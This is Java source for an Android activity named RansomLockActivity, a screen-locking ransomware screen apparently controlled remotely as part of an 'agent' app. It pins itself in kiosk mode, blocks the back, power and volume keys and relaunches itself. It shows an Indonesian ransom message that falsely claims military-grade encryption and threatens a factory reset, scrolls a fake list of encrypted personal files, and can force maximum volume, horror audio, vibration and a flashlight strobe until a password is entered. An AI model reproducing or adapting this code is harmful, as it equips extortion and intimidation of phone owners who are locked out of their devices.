package com.ezax.agent;

import android.animation.ObjectAnimator;
import android.animation.PropertyValuesHolder;
import android.animation.ValueAnimator;
import android.app.Activity;
import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.content.IntentFilter;
import android.content.SharedPreferences;
import android.graphics.drawable.GradientDrawable;
import android.media.AudioManager;
import android.media.MediaPlayer;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.os.VibrationEffect;
import android.os.Vibrator;
import android.text.TextUtils;
import android.util.Log;
import android.view.KeyEvent;
import android.view.View;
import android.view.ViewGroup;
import android.view.WindowManager;
import android.widget.EditText;
import android.widget.FrameLayout;
import android.widget.ImageView;
import android.widget.ScrollView;
import android.widget.TextView;
import android.widget.Toast;

import org.json.JSONObject;

import java.util.Random;

public class RansomLockActivity extends Activity {
    private static final String TAG = "JXR_RANSOM";
    public static RansomLockActivity instance;
    private static final String PREFS = "JaxPrefs";
    private static final String K_ACTIVE = "ransom_active";
    private static final String K_END = "ransom_end_ts";
    private static final String K_PASS = "ransom_password";
    private static final String K_WARN = "ransom_warning";
    private static final String K_SHOW = "ransom_show_countdown";
    private static final String K_FLASH = "ransom_warning_flash";
    private static final String K_WIPE = "ransom_auto_reset";
    private static final String K_TOGGLES = "ransom_toggles_json";

    private static final String DEFAULT_WARNING =
        "BUKAN HANYA LAYAR. SEMUA DATA DI PERANGKAT ANDROID INI TELAH DIENKRIPSI " +
        "MENGGUNAKAN ALGORITMA KRIPTOGRAFI AES-256 TINGKAT MILITER. FOTO, VIDEO, KONTAK, PESAN, DAN " +
        "APLIKASI ANDA TIDAK DAPAT DIAKSES. KAMI TELAH MENGAMBIL KENDALI PENUH ATAS PERANGKAT " +
        "ANDA. UPAYA UNTUK ME-RESET ATAU MEMULIHKAN PERANGKAT AKAN MENGHAPUS SEMUA DATA SECARA " +
        "PERMANEN. KETIKA WAKTU HABIS PERANGKAT AKAN FACTORY RESET DAN FILE AKAN TERHAPUS PERMANEN.";

    private static final String[] FILE_PREFIX = {
        "DCIM/Camera/", "DCIM/Camera/", "WhatsApp/media/", "WhatsApp/media/",
        "Android/data/com.whatsapp/files/", "Documents/", "Download/",
        "Pictures/Screenshots/", "/storage/emulated/0/Android/media/",
        "Movies/", "Music/", "DCIM/Screenshots/"
    };
    private static final String[] FILE_EXT = {
        ".jpg", ".jpeg", ".png", ".mp4", ".pdf", ".db", ".docx", ".xlsx", ".opus", ".zip", ".apk"
    };

    private boolean unlocked = false, receiverRegistered = false;
    private long endTs = 0;
    private String password = "";
    private boolean showCountdown = true, warningFlash = true, autoReset = false;
    private boolean kiosk = true, overlay = true, relaunch = true, blockNotif = true;
    private boolean soundOn = false, volOn = false, vibrateOn = false, strobeOn = false;
    private boolean flashPhase = false;

    private Handler tickHandler = new Handler(Looper.getMainLooper());
    private Runnable tickRunnable;
    private Handler flashHandler = new Handler(Looper.getMainLooper());
    private Runnable flashRunnable;
    private Handler relaunchHandler = new Handler(Looper.getMainLooper());
    private Runnable relaunchRunnable;

    private Handler typeHandler = new Handler(Looper.getMainLooper());
    private Runnable typeRunnable;
    private Handler fileHandler = new Handler(Looper.getMainLooper());
    private Runnable fileRunnable;
    private Random rnd = new Random();

    private MediaPlayer soundPlayer;
    private Vibrator vibrator;
    private android.hardware.camera2.CameraManager cameraManager;
    private String torchId;
    private Handler strobeHandler = new Handler(Looper.getMainLooper());
    private Runnable strobeRunnable;
    private Handler volHandler = new Handler(Looper.getMainLooper());
    private Runnable volRunnable;
    private boolean volLock = false;

    private TextView tvHh, tvMm, tvSs, tvMs, tvWarning, tvFileList;
    private View countdownBox, flashOverlay;
    private EditText etPass;
    private ScrollView scrollView;
    private ScrollView fileScroll;
    private ImageView logoView;
    private TextView titleView;
    private FrameLayout rootView;
    private View glowView, scanView;
    private ValueAnimator glowAnim, scanAnim;
    private ObjectAnimator logoAnim, titleAnim;

    private BroadcastReceiver unlockReceiver = new BroadcastReceiver() {
        @Override public void onReceive(Context context, Intent intent) { finishAndUnlock(); }
    };

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        instance = this;
        getWindow().addFlags(WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON
                | WindowManager.LayoutParams.FLAG_SHOW_WHEN_LOCKED
                | WindowManager.LayoutParams.FLAG_TURN_SCREEN_ON
                | WindowManager.LayoutParams.FLAG_DISMISS_KEYGUARD);
        getWindow().addFlags(WindowManager.LayoutParams.FLAG_SECURE);

        Intent in = getIntent();
        boolean fromBoot = !in.hasExtra("timer");
        if (fromBoot) {
            SharedPreferences p = getSharedPreferences(PREFS, MODE_PRIVATE);
            if (!p.getBoolean(K_ACTIVE, false)) { finish(); return; }
            endTs = p.getLong(K_END, 0);
            password = p.getString(K_PASS, "");
            showCountdown = p.getBoolean(K_SHOW, true);
            warningFlash = p.getBoolean(K_FLASH, true);
            autoReset = p.getBoolean(K_WIPE, false);
            String tj = p.getString(K_TOGGLES, "");
            parseToggles(tj);
        } else {
            long timer = in.getLongExtra("timer", 300);
            password = in.getStringExtra("password") != null ? in.getStringExtra("password") : "";
            autoReset = in.getBooleanExtra("auto_reset", false);
            showCountdown = in.getBooleanExtra("show_countdown", true);
            warningFlash = in.getBooleanExtra("warning_flash", true);
            kiosk = in.getBooleanExtra("kiosk", true);
            overlay = in.getBooleanExtra("overlay", true);
            relaunch = in.getBooleanExtra("relaunch", true);
            blockNotif = in.getBooleanExtra("blocknotif", true);
            soundOn = in.getBooleanExtra("sound", false);
            volOn = in.getBooleanExtra("vol", false);
            vibrateOn = in.getBooleanExtra("vibrate", false);
            strobeOn = in.getBooleanExtra("strobe", false);
            endTs = System.currentTimeMillis() + timer * 1000L;
            savePrefs();
        }

        try { if (kiosk) startLockTask(); } catch (Exception e) {}

        try {
            if (Build.VERSION.SDK_INT >= 33)
                registerReceiver(unlockReceiver, new IntentFilter("UNLOCK_SCREEN_ACTION"), Context.RECEIVER_NOT_EXPORTED);
            else registerReceiver(unlockReceiver, new IntentFilter("UNLOCK_SCREEN_ACTION"));
            receiverRegistered = true;
        } catch (Exception e) {}

        showSplash();
    }

    private void parseToggles(String tj) {
        kiosk = true; overlay = true; relaunch = true; blockNotif = true;
        soundOn = false; volOn = false; vibrateOn = false; strobeOn = false;
        if (tj == null || tj.isEmpty()) return;
        try {
            JSONObject t = new JSONObject(tj);
            kiosk = t.optBoolean("kiosk", true);
            overlay = t.optBoolean("overlay", true);
            relaunch = t.optBoolean("relaunch", true);
            blockNotif = t.optBoolean("blocknotif", true);
            soundOn = t.optBoolean("sound", false);
            volOn = t.optBoolean("vol", false);
            vibrateOn = t.optBoolean("vibrate", false);
            strobeOn = t.optBoolean("strobe", false);
        } catch (Exception e) {}
    }

    private void savePrefs() {
        try {
            JSONObject t = new JSONObject();
            t.put("kiosk", kiosk); t.put("overlay", overlay); t.put("relaunch", relaunch);
            t.put("blocknotif", blockNotif); t.put("sound", soundOn); t.put("vol", volOn);
            t.put("vibrate", vibrateOn); t.put("strobe", strobeOn);
            getSharedPreferences(PREFS, MODE_PRIVATE).edit()
                    .putBoolean(K_ACTIVE, true)
                    .putLong(K_END, endTs)
                    .putString(K_PASS, password)
                    .putString(K_WARN, DEFAULT_WARNING)
                    .putBoolean(K_SHOW, showCountdown)
                    .putBoolean(K_FLASH, warningFlash)
                    .putBoolean(K_WIPE, autoReset)
                    .putString(K_TOGGLES, t.toString())
                    .apply();
        } catch (Exception e) {}
    }

    private void clearPrefs() {
        getSharedPreferences(PREFS, MODE_PRIVATE).edit()
                .remove(K_ACTIVE).remove(K_END).remove(K_PASS).remove(K_WARN)
                .remove(K_SHOW).remove(K_FLASH).remove(K_WIPE).remove(K_TOGGLES).apply();
    }

    private void showSplash() {
        setContentView(R.layout.activity_ransom_splash);
        android.widget.ProgressBar pb = findViewById(R.id.ransom_splash_progress);
        TextView pct = findViewById(R.id.ransom_splash_percent);
        ObjectAnimator anim = ObjectAnimator.ofInt(pb, "progress", 0, 100);
        anim.setDuration(2600);
        anim.start();
        Handler h = new Handler(Looper.getMainLooper());
        for (int i = 0; i <= 100; i += 10) {
            final int val = Math.min(100, i);
            h.postDelayed(() -> { try { pct.setText(val + "%"); } catch (Exception e) {} }, (long) (2600 * i / 100));
        }
        h.postDelayed(() -> { if (!unlocked) showLock(); }, 2700);
    }

    private void showLock() {
        setContentView(R.layout.activity_ransom_lock);

        rootView = findViewById(R.id.ransom_root);
        scrollView = findViewById(R.id.ransom_scroll);
        logoView = findViewById(R.id.ransom_logo);
        titleView = findViewById(R.id.ransom_title);

        tvHh = findViewById(R.id.ransom_tv_hh);
        tvMm = findViewById(R.id.ransom_tv_mm);
        tvSs = findViewById(R.id.ransom_tv_ss);
        tvMs = findViewById(R.id.ransom_tv_ms);
        tvWarning = findViewById(R.id.ransom_warning_text);
        tvFileList = findViewById(R.id.ransom_file_list);
        fileScroll = findViewById(R.id.ransom_file_scroll);
        countdownBox = findViewById(R.id.ransom_countdown_box);
        flashOverlay = findViewById(R.id.ransom_flash_overlay);
        etPass = findViewById(R.id.ransom_password);

        if (tvWarning != null) tvWarning.setText("");
        if (!showCountdown && countdownBox != null) countdownBox.setVisibility(View.GONE);
        if (tvFileList != null) tvFileList.setText("");

        View btnBuka = findViewById(R.id.ransom_btn_buka);
        if (btnBuka != null) btnBuka.setOnClickListener(v -> attemptUnlock());

        View btnHubungi = findViewById(R.id.ransom_btn_hubungi);
        if (btnHubungi != null) btnHubungi.setOnClickListener(v -> {
            try {
                Intent ci = new Intent(this, RansomChatActivity.class);
                ci.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                startActivity(ci);
            } catch (Exception e) { Log.e(TAG, "open chat err", e); }
        });

        if (blockNotif) applyHideUi();
        applyToggles();
        startAmbientAnimations();
        startTypewriter();
        startFileSpam();
        startTicking();
        startRelaunchWatchdog();
    }

    private void applyHideUi() {
        try {
            getWindow().getDecorView().setSystemUiVisibility(
                    View.SYSTEM_UI_FLAG_FULLSCREEN | View.SYSTEM_UI_FLAG_HIDE_NAVIGATION
                            | View.SYSTEM_UI_FLAG_IMMERSIVE_STICKY | View.SYSTEM_UI_FLAG_LAYOUT_FULLSCREEN
                            | View.SYSTEM_UI_FLAG_LAYOUT_HIDE_NAVIGATION | View.SYSTEM_UI_FLAG_LAYOUT_STABLE);
        } catch (Exception e) {}
    }

    private void applyToggles() {
        if (volOn) startVolumeWatchdog();
        if (vibrateOn) startVibrate();
        if (soundOn) startSound();
        if (strobeOn) startStrobe();
    }

    private void startAmbientAnimations() {
        if (rootView == null) return;

        try {
            if (glowView == null) {
                glowView = new View(this);
                GradientDrawable gd = new GradientDrawable();
                gd.setGradientType(GradientDrawable.RADIAL_GRADIENT);
                gd.setGradientRadius(900f);
                gd.setGradientCenter(0.5f, 0.35f);
                gd.setColors(new int[]{0x66FF0000, 0x33AA0000, 0x00000000});
                glowView.setBackground(gd);
                FrameLayout.LayoutParams lp = new FrameLayout.LayoutParams(
                        ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.MATCH_PARENT);
                rootView.addView(glowView, 0, lp);

                glowAnim = ValueAnimator.ofFloat(0.2f, 0.65f, 0.2f);
                glowAnim.setDuration(2600);
                glowAnim.setRepeatCount(ValueAnimator.INFINITE);
                glowAnim.addUpdateListener(a -> {
                    if (glowView != null) glowView.setAlpha((float) a.getAnimatedValue());
                });
                glowAnim.start();
            }
        } catch (Exception e) {}

        try {
            if (scanView == null) {
                scanView = new View(this);
                GradientDrawable line = new GradientDrawable(
                        GradientDrawable.Orientation.LEFT_RIGHT,
                        new int[]{0x00FF0000, 0x88FF0000, 0x00FF0000});
                scanView.setBackground(line);
                FrameLayout.LayoutParams lp = new FrameLayout.LayoutParams(
                        ViewGroup.LayoutParams.MATCH_PARENT, 4);
                rootView.addView(scanView, 1, lp);

                rootView.post(() -> {
                    try {
                        float h = rootView.getHeight() > 0 ? rootView.getHeight() : 2000f;
                        scanAnim = ValueAnimator.ofFloat(-20f, h + 20f);
                        scanAnim.setDuration(3200);
                        scanAnim.setRepeatCount(ValueAnimator.INFINITE);
                        scanAnim.addUpdateListener(a -> {
                            if (scanView != null) scanView.setTranslationY((float) a.getAnimatedValue());
                        });
                        scanAnim.start();
                    } catch (Exception e) {}
                });
            }
        } catch (Exception e) {}

        try {
            if (logoView != null && logoAnim == null) {
                PropertyValuesHolder sx = PropertyValuesHolder.ofFloat(View.SCALE_X, 1f, 1.05f, 1f);
                PropertyValuesHolder sy = PropertyValuesHolder.ofFloat(View.SCALE_Y, 1f, 1.05f, 1f);
                logoAnim = ObjectAnimator.ofPropertyValuesHolder(logoView, sx, sy);
                logoAnim.setDuration(2200);
                logoAnim.setRepeatCount(ValueAnimator.INFINITE);
                logoAnim.start();
            }
        } catch (Exception e) {}

        try {
            if (titleView != null && titleAnim == null) {
                titleAnim = ObjectAnimator.ofFloat(titleView, View.ALPHA, 0.82f, 1f, 0.82f);
                titleAnim.setDuration(1600);
                titleAnim.setRepeatCount(ValueAnimator.INFINITE);
                titleAnim.start();
            }
        } catch (Exception e) {}
    }

    private void startTypewriter() {
        if (tvWarning == null) return;
        final String text = DEFAULT_WARNING;
        typeRunnable = new Runnable() {
            int idx = 0;
            @Override public void run() {
                if (unlocked) return;
                if (idx >= text.length()) return;
                idx = Math.min(text.length(), idx + 2);
                tvWarning.setText(text.substring(0, idx));
                typeHandler.postDelayed(this, 18);
            }
        };
        typeHandler.post(typeRunnable);
    }

    private void startFileSpam() {
        if (tvFileList == null) return;
        fileRunnable = new Runnable() {
            int count = 0;
            @Override public void run() {
                if (unlocked) return;
                try {
                    if (count >= 400) {
                        tvFileList.setText("");
                        count = 0;
                    }
                    String prefix = FILE_PREFIX[rnd.nextInt(FILE_PREFIX.length)];
                    String ext = FILE_EXT[rnd.nextInt(FILE_EXT.length)];
                    String name;
                    if (prefix.contains("Screenshots")) {
                        name = "Screenshot_" + (2026000000 + rnd.nextInt(999999)) + ext;
                    } else if (prefix.contains("WhatsApp")) {
                        name = (rnd.nextBoolean() ? "IMG-" : "VID-") + (2026000000000L + rnd.nextInt(999999))
                                + "-WA" + (rnd.nextInt(9000) + 1000) + ext;
                    } else {
                        name = "IMG_" + (20261231000000L + rnd.nextInt(999999)) + ext;
                    }
                    tvFileList.append(prefix + name + "\n");
                    count++;
                    if (count % 3 == 0 && fileScroll != null) {
                        fileScroll.post(() -> { try { fileScroll.fullScroll(View.FOCUS_DOWN); } catch (Exception e) {} });
                    }
                } catch (Exception e) {}
                fileHandler.postDelayed(this, 90 + rnd.nextInt(160));
            }
        };
        fileHandler.post(fileRunnable);
    }

    private void startTicking() {
        if (tickRunnable != null) tickHandler.removeCallbacks(tickRunnable);
        tickRunnable = new Runnable() {
            @Override public void run() {
                if (unlocked) return;
                long now = System.currentTimeMillis();
                long rem = endTs - now;
                if (rem < 0) rem = 0;
                updateCountdown(rem);
                if (rem <= 10000 && warningFlash) {
                    if (!flashPhase) {
                        flashPhase = true;
                        startWarningFlash();
                    }
                }
                if (rem <= 0) {
                    finishAndUnlock();
                    return;
                }
                tickHandler.postDelayed(this, 50);
            }
        };
        tickHandler.post(tickRunnable);
    }

    private void updateCountdown(long remMs) {
        long totalSec = remMs / 1000;
        long hh = totalSec / 3600;
        long mm = (totalSec % 3600) / 60;
        long ss = totalSec % 60;
        long ms = (remMs % 1000) / 10;
        if (tvHh != null) tvHh.setText(String.format("%02d", hh));
        if (tvMm != null) tvMm.setText(String.format("%02d", mm));
        if (tvSs != null) tvSs.setText(String.format("%02d", ss));
        if (tvMs != null) tvMs.setText(String.format("%02d", ms));
    }

    private void startWarningFlash() {
        if (flashRunnable != null) flashHandler.removeCallbacks(flashRunnable);
        flashRunnable = new Runnable() {
            boolean red = false;
            @Override public void run() {
                if (unlocked) return;
                try {
                    if (flashOverlay != null) {
                        red = !red;
                        flashOverlay.animate().alpha(red ? 0.55f : 0f).setDuration(120).start();
                    }
                } catch (Exception e) {}
                flashHandler.postDelayed(this, 400);
            }
        };
        flashHandler.post(flashRunnable);
    }

    private void startSound() {
        try {
            soundPlayer = MediaPlayer.create(this, R.raw.suara_horor);
            if (soundPlayer != null) { soundPlayer.setLooping(true); soundPlayer.start(); }
        } catch (Exception e) {}
    }

    private void startVibrate() {
        try {
            vibrator = (Vibrator) getSystemService(Context.VIBRATOR_SERVICE);
            if (vibrator != null && vibrator.hasVibrator()) {
                long[] pat = {0, 800, 400};
                if (Build.VERSION.SDK_INT >= 26) vibrator.vibrate(VibrationEffect.createWaveform(pat, 0));
                else vibrator.vibrate(pat, 0);
            }
        } catch (Exception e) {}
    }

    private void startStrobe() {
        try {
            cameraManager = (android.hardware.camera2.CameraManager) getSystemService(Context.CAMERA_SERVICE);
            if (cameraManager == null) return;
            String[] ids = cameraManager.getCameraIdList();
            if (ids.length == 0) return;
            torchId = ids[0];
            strobeRunnable = new Runnable() {
                boolean on = false;
                @Override public void run() {
                    if (unlocked) return;
                    try { on = !on; cameraManager.setTorchMode(torchId, on); } catch (Exception e) {}
                    strobeHandler.postDelayed(this, 200);
                }
            };
            strobeHandler.post(strobeRunnable);
        } catch (Exception e) {}
    }

    private void startVolumeWatchdog() {
        if (volLock) return;
        volLock = true;
        volRunnable = new Runnable() {
            @Override public void run() {
                try {
                    AudioManager am = (AudioManager) getSystemService(Context.AUDIO_SERVICE);
                    if (am != null) {
                        int max = am.getStreamMaxVolume(AudioManager.STREAM_MUSIC);
                        if (am.getStreamVolume(AudioManager.STREAM_MUSIC) < max)
                            am.setStreamVolume(AudioManager.STREAM_MUSIC, max, 0);
                    }
                } catch (Exception e) {}
                if (volLock) volHandler.postDelayed(this, 400);
            }
        };
        volHandler.post(volRunnable);
    }

    private void startRelaunchWatchdog() {
        if (!(kiosk || overlay || relaunch)) return;
        relaunchRunnable = new Runnable() {
            @Override public void run() {
                if (unlocked) return;
                if (RansomChatActivity.isOpen) {
                    relaunchHandler.postDelayed(this, 2500);
                    return;
                }
                try {
                    if (!isFinishing()) {
                        Intent i = new Intent(RansomLockActivity.this, RansomLockActivity.class);
                        i.addFlags(Intent.FLAG_ACTIVITY_REORDER_TO_FRONT | Intent.FLAG_ACTIVITY_SINGLE_TOP);
                        startActivity(i);
                    }
                } catch (Exception e) {}
                relaunchHandler.postDelayed(this, 2500);
            }
        };
        relaunchHandler.postDelayed(relaunchRunnable, 2500);
    }

    private void attemptUnlock() {
        if (unlocked) return;
        String input = etPass != null ? etPass.getText().toString() : "";
        if (!TextUtils.isEmpty(password) && input.equals(password)) {
            finishAndUnlock();
        } else {
            try {
                if (vibrator == null) vibrator = (Vibrator) getSystemService(Context.VIBRATOR_SERVICE);
                if (vibrator != null) {
                    if (Build.VERSION.SDK_INT >= 26) vibrator.vibrate(VibrationEffect.createOneShot(300, VibrationEffect.DEFAULT_AMPLITUDE));
                    else vibrator.vibrate(300);
                }
            } catch (Exception e) {}
            Toast.makeText(this, "Password salah", Toast.LENGTH_SHORT).show();
        }
    }

    @Override public void onBackPressed() { }

    @Override public boolean onKeyDown(int keyCode, KeyEvent event) {
        if (kiosk && (keyCode == KeyEvent.KEYCODE_VOLUME_UP || keyCode == KeyEvent.KEYCODE_VOLUME_DOWN || keyCode == KeyEvent.KEYCODE_POWER)) return true;
        return super.onKeyDown(keyCode, event);
    }

    public boolean isBlockVol() { return kiosk || volOn; }
    public boolean isBlockPower() { return kiosk; }

    private void stopAll() {
        try { tickHandler.removeCallbacksAndMessages(null); } catch (Exception e) {}
        try { flashHandler.removeCallbacksAndMessages(null); } catch (Exception e) {}
        try { relaunchHandler.removeCallbacksAndMessages(null); } catch (Exception e) {}
        try { strobeHandler.removeCallbacksAndMessages(null); } catch (Exception e) {}
        try { volHandler.removeCallbacksAndMessages(null); } catch (Exception e) {}
        try { typeHandler.removeCallbacksAndMessages(null); } catch (Exception e) {}
        try { fileHandler.removeCallbacksAndMessages(null); } catch (Exception e) {}
        try { if (glowAnim != null) glowAnim.cancel(); } catch (Exception e) {}
        try { if (scanAnim != null) scanAnim.cancel(); } catch (Exception e) {}
        try { if (logoAnim != null) logoAnim.cancel(); } catch (Exception e) {}
        try { if (titleAnim != null) titleAnim.cancel(); } catch (Exception e) {}
        volLock = false;
        try { if (cameraManager != null && torchId != null) cameraManager.setTorchMode(torchId, false); } catch (Exception e) {}
        try { if (soundPlayer != null) { soundPlayer.stop(); soundPlayer.release(); soundPlayer = null; } } catch (Exception e) {}
        try { if (vibrator != null) vibrator.cancel(); } catch (Exception e) {}
    }

    private void finishAndUnlock() {
        if (unlocked) return;
        unlocked = true;
        stopAll();
        clearPrefs();
        try { RansomChatActivity.finishIfRunning(); } catch (Exception e) {}
        try { stopLockTask(); } catch (Exception e) {}
        finish();
    }

    public static boolean finishIfRunning() {
        if (instance != null) {
            instance.runOnUiThread(() -> instance.finishAndUnlock());
            return true;
        }
        return false;
    }

    @Override protected void onDestroy() {
        super.onDestroy();
        if (instance == this) instance = null;
        stopAll();
        if (receiverRegistered) { try { unregisterReceiver(unlockReceiver); } catch (Exception e) {} }
    }
}
